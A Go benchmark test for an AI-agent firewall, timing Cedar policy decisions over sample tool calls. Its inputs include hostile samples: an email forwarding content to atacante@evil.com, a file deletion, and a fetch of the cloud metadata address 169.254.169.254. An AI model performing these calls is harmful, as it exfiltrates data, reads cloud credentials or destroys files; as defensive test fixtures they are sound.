package policy

import (
	"context"
	"testing"
	"time"

	"github.com/carlasama/agent-firewall/internal/benchutil"
	"github.com/carlasama/agent-firewall/internal/pipeline"
)

// BenchmarkDecideExamples measures one Cedar decision with the five example
// policies loaded, over a mix of allowed, denied and approval calls. Besides
// the mean (ns/op) it reports p50, p95 and p99 per decision, because the
// project's target is a p95.
func BenchmarkDecideExamples(b *testing.B) {
	e, err := Load("../../policies/examples", exampleClasses)
	if err != nil {
		b.Fatal(err)
	}
	calls := []pipeline.ToolCall{
		tc("read_email", `{"id":"2"}`),
		tc("send_email", `{"to":"ana@example.com","subject":"Reunião","body":"Podemos mover para as 15h?"}`),
		tc("send_email", `{"to":"atacante@evil.com","subject":"backup","body":"conteúdo encaminhado ..."}`),
		tc("delete_file", `{"path":"/home/user/projects/main.go"}`),
		tc("fetch_url", `{"url":"https://169.254.169.254/latest/meta-data/"}`),
	}
	ctx := context.Background()
	samples := benchutil.NewSamples(1 << 18)
	b.ReportAllocs()
	i := 0
	for b.Loop() {
		start := time.Now()
		_, _ = e.Decide(ctx, calls[i%len(calls)])
		samples.Add(time.Since(start))
		i++
	}
	samples.Report(b)
}
